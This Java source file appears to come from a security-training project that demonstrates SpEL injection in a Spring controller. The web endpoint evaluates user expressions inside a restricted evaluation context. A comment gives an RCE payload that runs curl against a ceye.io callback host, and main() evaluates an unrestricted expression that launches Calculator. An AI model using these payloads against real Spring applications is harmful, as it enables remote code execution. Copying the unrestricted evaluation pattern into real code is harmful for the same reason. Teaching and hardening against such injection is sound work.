package org.joychou.controller;

import org.springframework.expression.ConstructorResolver;
import org.springframework.expression.EvaluationContext;
import org.springframework.expression.ExpressionParser;
import org.springframework.expression.MethodResolver;
import org.springframework.expression.PropertyAccessor;
import org.springframework.expression.spel.SpelEvaluationException;
import org.springframework.expression.spel.SpelMessage;
import org.springframework.expression.spel.standard.SpelExpressionParser;
import org.springframework.expression.spel.support.ReflectivePropertyAccessor;
import org.springframework.expression.spel.support.StandardEvaluationContext;
import org.springframework.web.bind.annotation.GetMapping;
import org.springframework.web.bind.annotation.RequestMapping;
import org.springframework.web.bind.annotation.RestController;
import org.springframework.web.util.HtmlUtils;

import java.util.Collections;


/**
 * SpEL Injection
 *
 * @author JoyChou @2019-01-17
 */
@RestController
public class SpEL {

    /**
     * SpEL to RCE
     * http://localhost:8080/spel/vul/?expression=xxx.
     * xxx is urlencode(exp)
     * exp: T(java.lang.Runtime).getRuntime().exec("curl xxx.ceye.io")
     */
    @GetMapping("/spel/vuln")
    public String rce(String expression) {
        ExpressionParser parser = new SpelExpressionParser();
        // Restricted context (SimpleEvaluationContext is unavailable in this Spring version):
        // no type references (T(...)), no constructors, no method calls, no bean references and
        // read-only property access.
        Object value = parser.parseExpression(expression).getValue(createRestrictedContext());
        return HtmlUtils.htmlEscape(String.valueOf(value), "UTF-8");
    }

    private static EvaluationContext createRestrictedContext() {
        StandardEvaluationContext context = new StandardEvaluationContext();
        context.setTypeLocator(typeName -> {
            throw new SpelEvaluationException(SpelMessage.TYPE_NOT_FOUND, typeName);
        });
        context.setConstructorResolvers(Collections.<ConstructorResolver>emptyList());
        context.setMethodResolvers(Collections.<MethodResolver>emptyList());
        context.setBeanResolver(null);
        context.setPropertyAccessors(Collections.<PropertyAccessor>singletonList(new ReadOnlyReflectivePropertyAccessor()));
        return context;
    }

    /**
     * Reflective property reads only; writes (assignment) are refused.
     */
    private static class ReadOnlyReflectivePropertyAccessor extends ReflectivePropertyAccessor {
        @Override
        public boolean canWrite(EvaluationContext context, Object target, String name) {
            return false;
        }
    }

    public static void main(String[] args) {
        ExpressionParser parser = new SpelExpressionParser();
        String expression = "T(java.lang.Runtime).getRuntime().exec(\"open -a Calculator\")";
        String result = parser.parseExpression(expression).getValue().toString();
        System.out.println(result);
    }
}

